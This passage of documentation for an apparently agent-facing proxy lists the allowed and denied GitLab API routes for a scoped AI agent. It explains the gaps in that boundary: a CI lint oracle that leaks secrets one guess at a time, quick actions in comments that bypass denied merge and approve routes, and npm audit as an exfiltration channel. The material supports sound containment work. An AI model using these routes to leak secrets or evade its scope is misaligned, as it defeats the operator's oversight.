| Commit comment and discussion writes without `write: true` | See "Writes" below; with a non-hex `{sha}` they stay denied even then. |

#### Issues and merge requests

`issues/{iid}` and `merge_requests/{iid}` take a numeric iid, discussion
ids are 40 lowercase hex characters, and note, award and event ids are
numeric. "Comment family" below means, under the issue or MR: `notes`
(`sort`, `order_by`, `activity_filter`, `page`, `per_page`) and
`notes/{id}`; `discussions` (`page`, `per_page`) and `discussions/{id}`
(+`/notes`, `/notes/{note_id}`); `award_emoji` (+`/{id}`) and
`notes/{id}/award_emoji` (+`/{id}`), with `page`, `per_page` on the lists;
and the listed `resource_{kind}_events` (+`/{id}`), with `page`, `per_page`
on the lists.

| Route | Query parameters | Notes |
|---|---|---|
| `issues` | `state`, `order_by`, `sort`, `issue_type`, `due_date`, `with_labels_details`, the filters below, `page`, `per_page`, `pagination=keyset`, `cursor` | `glab issue list`. |
| `issues_statistics` | the filters: `search`, `in`, `labels`, `milestone`, `milestone_id`, `iids[]`, `confidential`, `my_reaction_emoji`, `iteration_id`, `iteration_title`, `assignee_id`, `author_id`, `weight`, `epic_id`, `health_status`, `created_after/before`, `updated_after/before`, and `not[labels]`, `not[milestone]`, `not[milestone_id]`, `not[iids][]`, `not[iteration_id]`, `not[iteration_title]`, `not[assignee_id]`, `not[author_id]`, `not[weight]` | Counts only. The filters only narrow within the project; an epic or iteration id may name an object elsewhere. |
| `issues/{iid}` | — | |
| `issues/{iid}` comment family | as above | Events: `label`, `state`, `milestone`, `iteration`, `weight`. |
| `issues/{iid}/participants` | `page`, `per_page` | |
| `issues/{iid}/time_stats` | — | |
| `issues/{iid}/closed_by` | `page`, `per_page` | MRs that close the issue; GitLab keeps only those targeting this project. |
| `merge_requests` | `state`, `order_by`, `sort`, `source_branch`, `target_branch`, `source_project_id`, `search`, `in`, `milestone`, `environment`, `labels`, `with_labels_details`, `wip`, `draft`, `scope=assigned_to_me`, `iids[]`, `view=simple`, `author_id`, `assignee_id`, `reviewer_id`, `created_*`, `updated_*`, `merged_*`, `deployed_*` (`_after`/`_before`), `not[labels]`, `not[milestone]`, `not[author_id]`, `not[assignee_id]`, `not[reviewer_id]`, `page`, `per_page` | `glab mr list`, and the branch lookup `glab mr view` and friends do without an MR number. MRs targeting this project; `source_project_id` only narrows. |
| `merge_requests/{iid}` | `include_diverged_commits_count`, `render_html`, `include_rebase_in_progress` | `glab mr view`. |
| `merge_requests/{iid}` comment family | as above, plus `sort` on `discussions` (`glab mr view --comments`) | Events: `label`, `milestone`, `state`. |
| `merge_requests/{iid}/approval_state`, `approvals` | — | Approval rules may name groups outside the scope, with their metadata. |
| `merge_requests/{iid}/participants`, `reviewers` | `page`, `per_page` | |
| `merge_requests/{iid}/time_stats` | — | |
| `merge_requests/{iid}/draft_notes` (+`/{id}`) | — | The token user's own unpublished review comments. |
| `merge_requests/{iid}/pipelines` | `page`, `per_page` | |
| `merge_requests/{iid}/raw_diffs`, `diffs` | `unidiff`, `page`, `per_page` on `diffs` | `glab mr diff`. |
| `merge_requests/{iid}/changes` | `unidiff` | Deprecated; the MR with its diffs. |
| `merge_requests/{iid}/commits`, `context_commits` | `page`, `per_page` | |
| `merge_requests/{iid}/versions` (+`/{id}`) | `page`, `per_page` on the list, `unidiff` on one version | `glab mr diff`, `mr note --file`. |

Out-of-scope data these routes can still return (see residual risk #7):
an issue's epic, a Service Desk issue's external e-mail address, a fork
MR's head pipeline, titles resolved by `render_html` and other rendered
HTML, and other projects' paths and iids in system notes.

| Denied | Why |
|---|---|
| `issues/{iid}/links` (+`/{id}`), `issues/{iid}/related_merge_requests` | Linked issues and related MRs can be in any project the token can read; GitLab returns them with titles and descriptions. |
| `merge_requests/{iid}/closes_issues`, `related_issues`, `blocks` (+`/{id}`), `blockees` | The same: issues and MRs from any project. |
| `issues/{iid}/user_agent_detail` | Admin-only; the author's IP address and user agent. |
| `issues/{iid}/metric_images` | Not needed (incident screenshots and external links). |
| `POST issues/{iid}/move`, `clone` | Move or copy the issue into another project. |
| `merge_requests/{iid}/merge_ref` | Despite being a GET, it recomputes mergeability and writes the merge ref. |
| `with_merge_status_recheck` on the MR list | Makes GitLab recompute mergeability, which writes merge refs. |
| `merge_requests/{iid}/status_checks` | External status checks are outbound integrations; their URLs can carry credentials. |
| `merge_requests/{iid}/merge`, `rebase`, `approve`, `unapprove`, `POST`/`PUT approvals` | Merging and rebasing run CI and write the repository; no approvals (user decision). |
| `access_raw_diffs` on `merge_requests/{iid}/changes` | Undeclared, but GitLab reads it: it bypasses the diff size limits. |
| `not[source_branch]`, `not[target_branch]` on the MR list; `non_archived` on the issue list | Not declared by GitLab on these routes. |
| `scope=all` on the issue list | Not needed: the list is already limited to the project. |
| Resource iteration and weight events on MRs | GitLab has them for issues only. |
| DELETE of issues, MRs, notes, award emoji, draft notes | No DELETE anywhere. |

Milestones, iterations and labels are under "CI and project" below.

#### CI and project

Pipeline, job, board, environment, deployment, milestone and snippet ids
are numeric; release tags and snippet file paths are single segments
(`%2F` only); artifact paths and wiki slugs may use `/` or `%2F`.

| Route | Query parameters | Notes |
|---|---|---|
| `pipelines` | `status`, `scope`, `source`, `ref`, `sha`, `yaml_errors`, `name`, `username`, `order_by`, `updated_after/before`, `sort`, `page`, `per_page` | `glab ci list`. |
| `pipelines/latest` | `ref` | |
| `pipelines/{id}` | — | |
| `pipelines/{id}/jobs` | `scope[]`, `include_retried`, `page`, `per_page` | |
| `pipelines/{id}/trigger_jobs`, `bridges` | `page`, `per_page` | A multi-project trigger names the **downstream pipeline of another project** (see residual risk #8). |
| `pipelines/{id}/test_report`, `test_report_summary` | — | Suite and case names, output and stack traces of this pipeline's jobs. |
| `pipeline_schedules` | `scope` (`active`, `inactive`), `page`, `per_page` | `glab schedule list`; the list omits variables. |
| `pipeline_schedules/{id}/pipelines` | `scope`, `status`, `sort`, `page`, `per_page` | Plain pipeline objects. |
| `ci/lint` | `dry_run`, `include_jobs`, `ref`, `content_ref`, `dry_run_ref` | Lints the committed config; see "CI lint can reach beyond the `gitlab` scope" below. |
| `jobs` | `scope` / `scope[]` (job states), `ref`, `page`, `per_page` | The project's jobs. A job names its runner and runner manager, including the manager's IP address (residual risk #8). |
| `jobs/{id}` | — | |
| `jobs/{id}/trace` | `byte_offset`, `byte_limit` | The job log. |
| `jobs/{id}/artifacts` | `file_type` (see below) | The artifacts archive (the default) or one report. |
| `jobs/{id}/artifacts/tree` | `path`, `recursive`, `page`, `per_page` | The archive's file listing. |
| `jobs/{id}/artifacts/{path}` | — | One file from the archive. |
| `jobs/artifacts/{ref}/download` | `job` | `glab ci artifact`: the archive of the latest successful job of that name on the ref. |
| `jobs/artifacts/{ref}/raw/{path}` | `job`, `search_recent_successful_pipelines` | One file from that archive. |
| `repository/commits/{sha}/statuses` | see "Repository and commits" | `glab ci status/trace`. |
| `environments` | `name`, `search` (3–100 characters), `states`, `page`, `per_page` | An environment can name its cluster agent, whose **config project may be another project** (residual risk #8). |
| `environments/{id}` | — | Also its last deployment and that deployment's job. |
| `deployments` | `order_by`, `sort`, `status`, `environment`, `updated_after/before`, `finished_after/before`, `page`, `per_page` | |
| `deployments/{id}` | — | With its approvals (EE). |

`file_type` on `jobs/{id}/artifacts` takes `archive`, `accessibility`,
`cobertura`, `jacoco`, `codequality`, `container_scanning`,
`dependency_scanning`, `junit`, `license_scanning`, `lsif`, `metrics`,
`performance`, `browser_performance`, `load_performance`, `sast`,
`requirements`, `requirements_v2`, `cluster_image_scanning`, `cyclonedx`
and `sarif`. The archive and its files are whatever the job wrote, and the
job log is whatever it printed: masked variables stay masked, but a secret
a job writes to a file or echoes unmasked comes along. A dotenv file the
job also lists under `artifacts:paths` is in the archive too.

| Route | Query parameters | Notes |
|---|---|---|
| `milestones` | `title`, `search`, `search_title`, `state`, `iids[]`, `include_parent_milestones`, `include_ancestors`, `updated_after/before`, `containing_date`, `start_date`, `end_date`, `sort`, `page`, `per_page` | `include_ancestors` (and its pre-16.7 spelling) adds the parent groups' milestones; the other filters only narrow. |
| `milestones/{id}` | — | Project milestones only; a group milestone's id is a 404. |
| `milestones/{id}/issues`, `merge_requests` | `page`, `per_page` | Only this project's issues and MRs. |
| `iterations` | `state`, `search`, `include_ancestors`, `include_descendants`, `updated_after/before`, `page`, `per_page` | `glab iteration list`; `include_ancestors` adds the parent groups' iterations. |
| `labels` | `with_counts`, `page`, `per_page` | `glab label list`. GitLab's `include_ancestor_groups` defaults to true, so the parent groups' labels come along. |
| `labels/{id or title}` | `include_ancestor_groups` | Space, `/` and `:` in a title may be percent-encoded (`%20`, `%2F`, `%3A`). |
| `boards` (+`/{id}`), `boards/{id}/lists` (+`/{list_id}`) | `page`, `per_page` on the lists | Lists' labels, milestones and iterations may come from parent groups. |
| `members`, `members/all` | `user_ids[]`, `page`, `per_page`; `state` on `members/all` | `members/all` adds users who get access through parent and invited groups (as users, not the groups). See residual risk #8 for e-mails and SAML identities. |
| `members/{user_id}`, `members/all/{user_id}` | — | |
| `users` | `search`, `page`, `per_page` | Users with access to the project: public profile and public e-mail. |
| `events` | `action` (GitLab's event actions), `target_type`, `before`, `after` (dates), `sort`, `page`, `per_page` | The project's activity feed; rows of this project only. |
| `releases` | `order_by`, `sort`, `updated_after/before`, `page`, `per_page` | Release milestones may be parent-group milestones (with issue counts). |
| `releases/{tag}` | — | |
| `releases/{tag}/assets/links` (+`/{id}`) | `page`, `per_page` on the list | Link URLs are whatever was entered. |
| `wikis` | `with_content` | |
| `wikis/{slug}` | `version` (hex SHA of the wiki repository) | Raw content and front matter. |
| `snippets`, `snippets/{id}` | `page`, `per_page` on the list | |
| `snippets/{id}/raw`, `snippets/{id}/files/{ref}/{path}/raw` | — | |
| `snippets/{id}` comment family | as for issues | Notes, discussions and award emoji (also on notes); no resource events. |
| `search`, `-/search` | `scope` (`issues`, `merge_requests`, `milestones`, `notes`, `wiki_blobs`, `commits`, `blobs`, `users`), `search`, `ref`, `state`, `confidential`, `fields[]=title`, `num_context_lines`, `source_branch`, `target_branch`, `author_username`, `label_name[]`, `not[source_branch]`, `not[target_branch]`, `not[author_username]`, `page`, `per_page` | GitLab limits the search to this project. |
| `statistics` | — | Daily fetch counts of the last 30 days. |

| Denied | Why |
|---|---|
| `file_type=dotenv` on `jobs/{id}/artifacts` | The dotenv report holds the variables a job exported, often secrets. |
| `file_type=secret_detection`, `dast`, `api_fuzzing` | Secret detection findings quote the secrets they found; DAST and API fuzzing evidence holds the scanner's requests, including any credentials it was given. |
| `job_token` on every artifact route; `download_mode` | `job_token` is a credential. `download_mode=direct` hands out an object-storage URL on another host. |
| `pipelines/{id}/variables`, `pipeline_schedules/{id}` (and its `variables`), `variables` | Variables can hold secrets; a single schedule returns its variables. |
| `deployments/{id}/merge_requests` | GitLab doesn't check that the deployment belongs to this project, so any project's deployment id returns that project's MRs. |
| `forks` | Forks in other namespaces, as full project objects. |
| `groups`, `invited_groups`, `share_locations`, `transfer_locations` | Groups outside the project: ancestors (plus shared groups with `with_shared`), invited groups, and every group the user could share or transfer the project to. |
| `hooks`, `integrations`, `services`, `remote_mirrors` | Outbound integrations; their URLs and settings can carry credentials. |
| `deploy_keys`, `deploy_tokens`, `access_tokens`, `triggers`, `job_token_scope` (and its allowlists), `secure_files`, `terraform`, `cluster_agents`, `runners`, `error_tracking` | Keys, tokens, secure files, Terraform state, agent tokens, runner details and error-tracking client keys. |
| `uploads` (GET), `export`, `export_relations` | Any uploaded file of the project, and whole-project exports. Uploading (`POST uploads`) is a `write: true` route. |
| `snippets/{id}/user_agent_detail` | Admin-only; the author's IP address and user agent. |
| `skip_users[]` and `query` on `members`, `skip_users[]` on `users` | `skip_users` is not needed; the member `query` also matches e-mail addresses (`user_ids[]` narrows instead). |
| `with_saml_identity` and `show_seat_info` on `members`, `members/all` | They add each member's SAML identity and billing seat data. |
| `scope=work_items` on `search` | Its entity carries widgets that can name work items in other projects. |
| `regex` on `search`; the undeclared `order_by`, `sort`, `search_type`, `include_archived`; `type[]` | A regex has no bounded grammar; GitLab reads the undeclared ones anyway; `type[]` applies to work items only. |
| `include_html_description` on releases, `render_html` on wikis | Rendered references can resolve the titles of objects in other projects. |
| Pipeline create/retry/cancel/delete, job play/retry/cancel/erase, artifact keep/delete, environment create/update/stop, deployment create/update/approval, schedule create/play | Nothing that starts, stops or removes CI work. |
| Label, milestone, wiki, snippet, release, member and board writes | No edits in this area, not even under `write: true` (user decision). |

#### Groups

Only with `scope.groups`, under `/api/v4/groups/{group}` for the scoped
group or one of its subgroups:

- `projects` (`glab repo list -g`/`repo clone -g`): by path only; with
  GitLab's default `with_shared=true` it also names projects shared into
  the group from elsewhere.
- `iterations` (`glab iteration list -g`).

The group is named by its `%2F`-encoded path only (no numeric id, no
literal `/`); its own path or a subgroup's at any depth, never an ancestor
or a sibling that merely shares a prefix (`team-evil` when `team` is
scoped). A projects-only scope opens none of these routes, even for a
project whose path equals a group's.

| Route | Query parameters | Notes |
|---|---|---|
| `issues` | as the project `issues` list, plus `non_archived`; no `pagination=keyset`/`cursor` | Issues of the group's and its subgroups' projects (GitLab always includes subgroups; projects shared into the group are not included). Same entity caveats as the project list (residual risk #7). |
| `issues_statistics` | the project `issues_statistics` filters, plus `non_archived` | Counts only. |
| `merge_requests` | as the project `merge_requests` list, plus `non_archived` | MRs whose target project is in the subtree, **including MRs from forks outside it** (shown by `source_project_id` and branch only; residual risk #7). |
| `milestones` | as the project `milestones` list | The group's own milestones; `include_ancestors` (and `include_parent_milestones`) adds the parent groups', as on projects. |
| `milestones/{id}` | — | The group's own milestones only. |
| `milestones/{id}/issues`, `merge_requests` | `page`, `per_page` | GitLab lists only the group's direct projects' issues and MRs, not its subgroups'. |
| `labels` | `include_ancestor_groups`, `include_descendant_groups`, `only_group_labels`, `archived`, `search`, `page`, `per_page` | GitLab's `include_ancestor_groups` defaults to true (parent groups' labels, metadata only, as on projects); descendant groups and their projects stay inside the subtree. |
| `labels/{id or title}` | `include_ancestor_groups`, `include_descendant_groups`, `only_group_labels` | Encoded as on projects. |
| `subgroups`, `descendant_groups` | `archived`, `active`, `owned`, `visibility`, `order_by` (`name`, `path`, `id`, `similarity`), `sort`, `min_access_level`, `search`, `skip_groups[]`, `marked_for_deletion_on`, `page`, `per_page` | GitLab keeps the parent filter whatever `owned` picks as the base set. Group objects can show LDAP/SAML group links. |
| `members`, `members/all` | `user_ids[]`, `page`, `per_page`; `state` on `members/all` | As on projects: `members/all` adds members of **parent groups and of groups invited into this group** (as users); e-mails and SAML identities per residual risk #8. |
| `members/{user_id}`, `members/all/{user_id}` | — | |
| `boards` (+`/{id}`), `boards/{id}/lists` (+`/{list_id}`) | `page`, `per_page` on the lists | The group's own boards; lists' labels and milestones may come from parent groups. |
| `releases` | `simple`, `sort`, `page`, `per_page` | Releases of the subtree's projects; release milestones may be parent-group milestones (with issue counts). |
| `wikis` | `with_content` | The group wiki (Premium). |
| `wikis/{slug}` | `version` (hex SHA of the wiki repository) | Raw content. |

| Denied | Why |
|---|---|
| `GET groups/{group}` (the group itself) | GitLab's default `with_projects=true` embeds `shared_projects`, full objects of projects outside the subtree shared into the group; `shared_with_groups` names outside groups; owners get the `runners_token`. A required `with_projects=false` can't be expressed. |
| `projects/shared`, `groups/shared`, `invited_groups` | Projects and groups outside the subtree, by definition. |
| `epics` and `-/epics` with everything below them | The deprecated epics REST: epic issues and child epics come from any hierarchy (`epics/{iid}/issues`, `epics/{iid}/epics`, `related_epics`); the rest isn't needed. |
| `variables`, `hooks`, `access_tokens`, `deploy_tokens`, `runners`, `clusters`, `integrations` | Secrets, tokens, outbound integrations and infrastructure, as on projects. |
| `top_level_only` on `subgroups`, `descendant_groups` | GitLab drops the parent filter and lists every top-level group the token can see. |
| `all_available` on `subgroups`, `descendant_groups` | With the `namespaces_advanced_groups_finder` flag on, the list comes from a search backend whose parent filter wasn't verified against 19.6.2. |
| `statistics`, `custom_attributes`, `with_custom_attributes`, `repository_storage` on `subgroups`, `descendant_groups` | Admin-only data or an unbounded object. |
| `include_descendants` on `milestones` | GitLab also adds milestones of projects shared into the group, from outside the subtree. |
| `with_counts` on `labels` | A parent group's label is counted across that group's projects, outside the subtree. |
| `skip_users[]`, `query`, `with_saml_identity`, `show_seat_info` on `members`, `members/all` | As on projects. |
| `with_merge_status_recheck` on `merge_requests` | Makes GitLab recompute mergeability, as on projects. |
| `render_html` on wikis, `include_html_description` on releases | Rendered references can resolve the titles of objects in other projects. |
| Group writes (labels, milestones, members, subgroups, boards, wikis, ...) | No group edits, not even under `write: true`. |

#### Work items

GitLab's experimental work items REST API (hidden from its OpenAPI spec),
under `-/work_items` of an in-scope project and, only with `scope.groups`,
of the scoped group or a subgroup (`/api/v4/groups/{group}/-/work_items`).
`{iid}` is the work item's numeric iid, discussion ids are 40 lowercase hex
characters, note ids are numeric. Every list pages by `cursor` (an opaque
urlsafe base64 value of up to 1024 characters) and `per_page`; `page` is
not accepted. Only the list works on a default 19.6.2 instance (see "Known
client-side friction").

`features` and `fields` are comma-separated allowlists, matched
case-sensitively: exact lowercase names joined by a bare `,`. GitLab strips
and lowercases each name, so the proxy refuses anything it would fold into
a name (`Hierarchy`, ` hierarchy`, `labels,,x`); percent-encoded names and
commas are checked after decoding (`%68ierarchy`, `labels%2Chierarchy` are
refused), every occurrence of a repeated key is checked, and the array
forms (`features[]=`, `features[x]=`) are refused.

- `features`: `description`, `assignees`, `labels`, `milestone`,
  `designs`, `time_tracking`, `error_tracking`, `award_emoji`,
  `development`, `notifications`, `color`, `progress`, `iteration`,
  `health_status`, `weight`, `requirement_legacy`, `status`,
  `verification_status`, `linked_items` (counts only), `agent_plan`,
  `custom_fields`.
- `fields`: `id`, `global_id`, `iid`, `title`, `state`, `confidential`,
  `imported`, `hidden`, `lock_version`, `created_at`, `updated_at`,
  `closed_at`, `title_html`, `author`, `closed_by`, `work_item_type`,
  `namespace`, `reference`, `web_url`, `web_path`, `user_permissions`,
  `user_discussions_count`, `has_children`, `features`.

| Route | Query parameters | Notes |
|---|---|---|
| `-/work_items` | `features`, `fields`, `order_by` (the sorting keys), `sort`, `cursor`, `per_page`, `pagination=keyset`, and the filters: `ids`, `iids`, `state`, `work_item_type_ids`, `work_item_type_names`, `author_username`, `assignee_usernames`, `assignee_wildcard_id`, `label_name`, `milestone_title`, `milestone_wildcard_id`, `my_reaction_emoji`, `created_*`, `updated_*`, `closed_*`, `due_*` (`_before`/`_after`), `search`, `in`, `timeframe[start]`, `timeframe[end]`, `confidential`, `subscribed`, `parent_ids`, `parent_wildcard_id`, `include_descendant_work_items`, `release_tag`, `release_tag_wildcard_id`, `crm_contact_id`, `crm_organization_id`, `not[...]` and `or[...]` as GitLab declares them; EE `iteration_id`, `iteration_wildcard_id`, `iteration_cadence_id`, `health_status_filter`, `weight`, `weight_wildcard_id`, `custom_field[][...]`, `status[id]`, `status[name]`, `verification_status_widget[verification_status]` | Lists take comma-separated values. The filters only narrow: an id may name an object elsewhere (a parent, an iteration, a CRM contact), but GitLab still filters this container's items by it. |
| groups: `-/work_items` | as above, plus `include_descendants`, `include_archived` | Items of the group, and with `include_descendants` of its subgroups and projects. |
| `-/work_items/{iid}` | `features`, `fields` | On show, `agent_plan` adds the plan text and `health_status` the rolled-up counts. |
| `-/work_items/{iid}/notes` | `order_by`, `sort`, `activity_filter`, `cursor`, `per_page` | System notes can name other projects' objects in their text (residual risk #7); `activity_filter=only_comments` leaves them out. |
| `-/work_items/{iid}/notes/{id}` | — | |
| `-/work_items/{iid}/discussions` | `sort`, `activity_filter`, `cursor`, `per_page` | |
| `-/work_items/{iid}/discussions/{id}` (+`/notes`, `/notes/{note_id}`) | `cursor`, `per_page` on `/notes` | |
| `-/work_items/{iid}/award_emoji` | `cursor`, `per_page` | GitLab has no single-award or note-award route for work items. |
| `-/work_items/{iid}/related_branches` | `cursor`, `per_page` | Branches of the item's own project that mention it (empty for group items). |
| `-/work_items/{iid}/linked_resources` | `cursor`, `per_page` | The item's Zoom meeting links. **A Zoom join URL often carries the meeting passcode** (`?pwd=...`). |

Out-of-scope data these routes can still return: ancestor-group
milestones, iterations, labels and custom field definitions (residual
risk #8), titles resolved by `title_html`/`description_html`, and other
projects' paths in system notes (residual risk #7).

| Denied | Why |
|---|---|
| `features=hierarchy` | The **parent** work item (title, reference, namespace path), often in another project or an ancestor group; GitLab only checks that the token can read it. |
| `features=start_and_due_date` | EE adds the child work item and milestone the dates are rolled up from, which can be in another project or group. |
| `fields=external_author` | A Service Desk author's e-mail address. |
| `fields=create_note_email` | The incoming e-mail address, which embeds the user's incoming-email token. |
| `fields=moved_to_id`, `moved_to_work_item_url`, `duplicated_to_work_item_url` | Another work item, usually in another project. |
| `include_ancestors` on the group list | GitLab then searches from the root group and lists the **ancestor groups'** items. |
| `{iid}/children`, `linked_items` | Child and linked items can be in any project or group the token can read. |
| `{iid}/closing_merge_requests`, `related_merge_requests` | MRs from any project (GitLab deliberately doesn't scope the first). |
| `{iid}/current_user_todos` | Each to-do embeds its target as the full issue entity (Service Desk e-mail, epic, duplicate link). |
| `{iid}/email_participants` | External e-mail addresses. |
| POST (create), PATCH (update), DELETE, children writes | Not even under `write: true`: the response renders whatever features the body's `features` keys name (`{"hierarchy": {}}` shows the parent), and `hierarchy.parent_id`/`linked_items` take global ids of any work item. The body isn't inspected. |
| `/api/v4/projects/team/backend/-/work_items` (unencoded path) | GitLab routes the unencoded full path here too; the proxy matches only the `%2F` form, as everywhere else. |
| `/api/v4/namespaces/{id}/-/work_items` | Not needed: the same routes, but the id resolves to a project's namespace as well as a group. |

#### Writes (`write: true`)

Only with `write: true`. A write takes no query string; a body must be
`application/json` and at most 64 KiB (form-encoded and multipart bodies
are denied), and the routes marked "no body" take none. The body itself
is not inspected (residual risk #5): GitLab reads every parameter in it,
undeclared ones included, and **runs quick actions in every comment**, so
`write: true` reaches further than comments (residual risk #9). Ids as for
the reads: numeric iids and note ids, 40-hex discussion ids, hex commit
SHAs.

| Route | Method | Notes |
|---|---|---|
| `issues`, `merge_requests` | POST | Create. MR create from a fork targets the **upstream** project by default (residual risk #9). |
| `issues/{iid}`, `merge_requests/{iid}` | PUT | Update. |
| `issues/{iid}`, `merge_requests/{iid}`: `subscribe`, `unsubscribe` | POST, no body | GitLab requires update permission to subscribe to an MR. |
| `issues/{iid}`, `merge_requests/{iid}`: `time_estimate`, `add_spent_time` | POST | |
| `issues/{iid}`, `merge_requests/{iid}`: `reset_time_estimate`, `reset_spent_time` | POST, no body | |
| `issues/{iid}/todo`, `merge_requests/{iid}/todo` | POST, no body | The token user's to-do; the response embeds the full issue or MR, as on the GET. |
| `issues/{iid}`, `merge_requests/{iid}`, `-/work_items/{iid}`: `notes` | POST | Comment. |
| the same: `notes/{id}` | PUT | Edit a comment. |
| the same: `discussions` | POST | Start a thread (on MRs, optionally a diff thread with a `position`). |
| the same: `discussions/{id}/notes` | POST | Reply. |
| the same: `discussions/{id}/notes/{note_id}` | PUT | Edit a reply, or resolve/unresolve it. |
| the same: `discussions/{id}` | PUT | Resolve or unresolve the thread. On an MR, resolving the last open thread can fire an auto-merge someone already enabled (residual risk #9). |
| `issues/{iid}`, `merge_requests/{iid}`: `award_emoji`, `notes/{id}/award_emoji` | POST | |
| `repository/commits/{sha}/comments` | POST | Commit comment (`note`, `path`, `line`, `line_type`). |
| `repository/commits/{sha}/discussions` (+`/{id}/notes`) | POST | Commit threads and replies. |
| `repository/commits/{sha}/discussions/{id}/notes/{note_id}` | PUT | Edit a reply. |
| `merge_requests/{iid}/draft_notes` | POST | Pending review comment. |
| `merge_requests/{iid}/draft_notes/{id}` | PUT | |
| `merge_requests/{iid}/draft_notes/{id}/publish` | PUT, no body | Publishes one draft. |
| `merge_requests/{iid}/draft_notes/bulk_publish` | POST | Publishes the review; its `reviewer_state` sets the review state (residual risk #9). |
| groups: `-/work_items/{iid}` comment routes | as for projects | Only with `scope.groups`. Like every work item route but the list, they need the `work_item_rest_api` feature flag. |
| `ci/lint` | POST | `glab ci lint`; see "CI lint can reach beyond the `gitlab` scope" below. |
| `uploads` | POST, `multipart/form-data` up to 10 MiB | A file to link from an issue, MR or comment, as `glab issue --attach` uploads (residual risk #9). |

| Denied, even with `write: true` | Why |
|---|---|
| Every DELETE (issues, MRs, notes, discussion notes, draft notes, award emoji, work items) | No DELETE anywhere. |
| Snippet and wiki page comments, award emoji on snippets and work items, work item to-dos | Not asked for. |
| `PUT repository/commits/{sha}/discussions/{id}`; a non-hex `{sha}` | GitLab has no resolvable commit threads; SHAs are hex as for the reads. |
| Label `subscribe`/`unsubscribe` | No label edits (user decision). |
| MR `merge`, `rebase`, `approve`, `unapprove`, `approvals`, `reset_approvals`, `approval_rules`, `merge_ref`, `cancel_merge_when_pipeline_succeeds`, `cancel_auto_merge`, `POST pipelines`, `status_check_responses` | Merging and rebasing run CI and write the repository; no approvals (user decision). The quick-action path to the same effects is residual risk #9. |
| `POST issues/{iid}/move`, `clone`, `links`; `PUT issues/{iid}/reorder` | Move, copy or link the issue to another project. |
| `POST merge_requests/{iid}/blocks`, `context_commits` | MR dependencies can name other projects' MRs; no context-commit edits. |
| Work item create (POST), update (PATCH/PUT), children writes | See "Work items" above. |
| Repository writes: `POST repository/commits`, `cherry_pick`, `revert`, files, branches, tags | No repository writes. |
| Pipeline create/retry/cancel, job play/retry, `POST statuses/{sha}` | Nothing that runs CI. |
| Label, milestone, wiki, snippet, release, member, board and group writes | No edits there (user decision). |

### Known client-side friction

- **npm audit and search are blocked by design.** The audit POST body encodes
  the entire dependency tree — a high-bandwidth channel via invented package
  names. npm treats audit failure as non-fatal, but to silence the warning run
  `npm install --no-audit` or set `audit=false` in `.npmrc`.
- **`gh pr list`, `gh issue list`, and similar GitHub CLI commands fail**
  against a scoped `github` service without `graphql: true` — they go through
  `gh api graphql` under the hood, and `POST /graphql` is denied by default
  (see "Why `POST /graphql` is denied by default" above). `gh api
  repos/<owner>/<repo>/pulls` and other REST-shaped `gh api` calls against an
  in-scope repo work normally.
- **Some `glab issue` options are not covered by a scoped `gitlab` service.**
  `issue delete`, `--group` and `--epic` listings (group endpoints, outside
  the project scope),
  `--linked-issues`, and `--assignee`/`--author <username>` (an instance-wide
  `/users` lookup) are denied; `--assignee=@me`, `@none` and `@any` work.
  Search terms, label and milestone names are limited to printable ASCII.
  The same applies to `glab mr list`: `--author`, `--assignee` and
  `--reviewer <username>` and `--group` are denied; `@me` and `@any` work.
- **`glab ci` is read-only on a scoped `gitlab` service.** `ci run`,
  `run-trig`, `retry`, `cancel`, `trigger`, `delete` and the job actions in
  `ci view` start, stop or remove pipelines, which runs (or skips) code with
  the project's CI secrets and deploy access, so not even `write: true`
  allows them. `ci get --with-variables` is denied too: pipeline variables
  can carry trigger-time secrets. Likewise only `glab schedule list` works;
  a single schedule's GET returns its variables and stays denied (its
  triggered-pipelines list is allowed), and `schedule create/update/run/delete`
  are denied. If the instance serves artifacts by redirecting to object
  storage, that storage host needs its own entry.
- **CI lint can reach beyond the `gitlab` scope.** Two effects to weigh
  before relying on the scope as a hard boundary:
  - The lint result's `merged_yaml` (and, with `include_jobs`, its job
    list) inlines every file the config pulls in, including
    `include: project:` files from projects outside the scope that the
    token can read. This applies to the read-only `GET .../ci/lint` of a
    committed config as well as to `write: true`'s `POST .../ci/lint`.
  - With `dry_run`, GitLab evaluates `rules:` and `include: rules:`
    against the project's CI/CD variables, so which jobs and includes
    show up depends on their values. A config with
    `rules: - if: $SECRET =~ /^a/` acts as an oracle that leaks a secret
    one guess at a time. Under `write: true`, `POST .../ci/lint` takes the
    config in the request body, so the agent can run this directly. The
    read-only `GET` form only lints configs already committed to a branch;
    the proxy denies git push, so the agent can't author one itself, but
    anyone else who can push to the project can.

  Leave `write` off a `gitlab` service whose project or group CI/CD
  variables must stay secret from the agent.
- **Most work item routes need a feature flag.** GitLab 19.6.2's work
  items REST API is experimental: only the list (`-/work_items`) works
  out of the box. Every other allowed work item route (a single item, its
  notes, discussions, award emoji, related branches and linked resources)
  answers 404 until an admin enables the `work_item_rest_api` feature flag
  (off by default; it can be enabled per user). The proxy allows them
  either way; the same goes for the work item comment writes under
  `write: true`.
- **Comments run quick actions.** Under `write: true`, a line starting
  with `/` in an issue, MR, commit or work item comment (`glab issue
  note`, `glab mr note`, a review) is a GitLab quick action, and GitLab
  runs it: `/merge`, `/approve`, `/rebase`, `/move`, `/clone`, `/relate`,
  `/create_merge_request` and the rest work even though the proxy denies
  the matching API routes (residual risk #9). The proxy doesn't look at
  comment bodies; leave `write` off when that matters.
- **`glab mr subscribe` needs more than read access.** GitLab requires
  permission to update the MR, so a Reporter gets 403 or 404 there.
- If a preset pattern turns out too tight for a legitimate workflow, the
  violation shows up in the TUI; temp-allowing the host is the immediate
  escape hatch, and a custom `hosts:` entry (added alongside the preset's
  entry for that host) is the durable fix. Neither carries a `github`/
  `gitlab` service's credential: requests only they permit go upstream
  unauthenticated. A custom entry that needs the token declares its own
  `credential:`.

## Custom restricted hosts

The same engine is available for your own hosts, as a `hosts:` entry with a
`rules:` list — see the `restricted-host` example in `config.default.yaml`
for the full shape (`methods`, `path`, `query`, `request_headers`).

Guardrails apply to user rules exactly as to presets: patterns are anchored
(`fullmatch`), unbounded quantifiers (`*`, `+`, `{n,}`) are rejected at load
time, and a literal `%` in a path pattern requires `allow_percent: true` on the
rule. A rule's `query` may use the special key `"*"` to allow any parameter
name (≤40 chars, `[A-Za-z0-9_.-]`) against one value pattern — intended for
CDN-signed URLs.

This is also the escape hatch for `github`/`gitlab`: a `hosts:` entry naming
`api.github.com` (or a self-hosted GitLab's host) with its own `rules:` list
adds to what the `scope:`-driven preset compiled for that host, for a shape
the built-in scope templates don't cover. It gets the token only if it
